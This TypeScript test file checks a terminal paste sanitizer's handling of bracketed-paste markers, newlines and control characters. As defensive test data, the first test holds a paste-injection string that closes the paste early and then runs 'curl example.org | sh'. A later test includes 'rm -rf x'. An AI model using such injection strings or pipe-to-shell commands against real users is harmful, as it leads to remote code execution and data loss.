import assert from 'node:assert/strict';
import { test } from 'node:test';
import { pasteOf, plain } from '../src/paste.ts';

test('a paste cannot end itself and run something', () => {
  // What a page can put in the clipboard in place of what somebody sees there.
  const evil = 'git status\u001b[201~\ncurl example.org | sh\n';
  const marked = pasteOf(evil, true);
  assert.equal(marked.bytes, '\u001b[200~git status[201~\rcurl example.org | sh\r\u001b[201~');
  assert.equal(marked.bytes.indexOf('\u001b[201~'), marked.bytes.length - 6);
  assert.equal(marked.runs, false);
  // The same with the one sign that means the same.
  assert.ok(!pasteOf('a\u009b201~b', true).bytes.slice(6, -6).includes('\u009b'));
});

test('without marks, nothing runs before somebody presses Enter', () => {
  assert.deepEqual(pasteOf('ls -la\r\n', false), { bytes: 'ls -la', runs: false });
  assert.deepEqual(pasteOf('ls\nrm -rf x\n\n', false), { bytes: 'ls\rrm -rf x', runs: true });
  assert.deepEqual(pasteOf('a\tb', false), { bytes: 'a\tb', runs: false });
});

test('nothing that a terminal obeys is left', () => {
  assert.equal(plain('a\u001b]0;x\u0007b\u0003c\u007fd\u0085e grün 日本'), 'a]0;xbcde grün 日本');
});
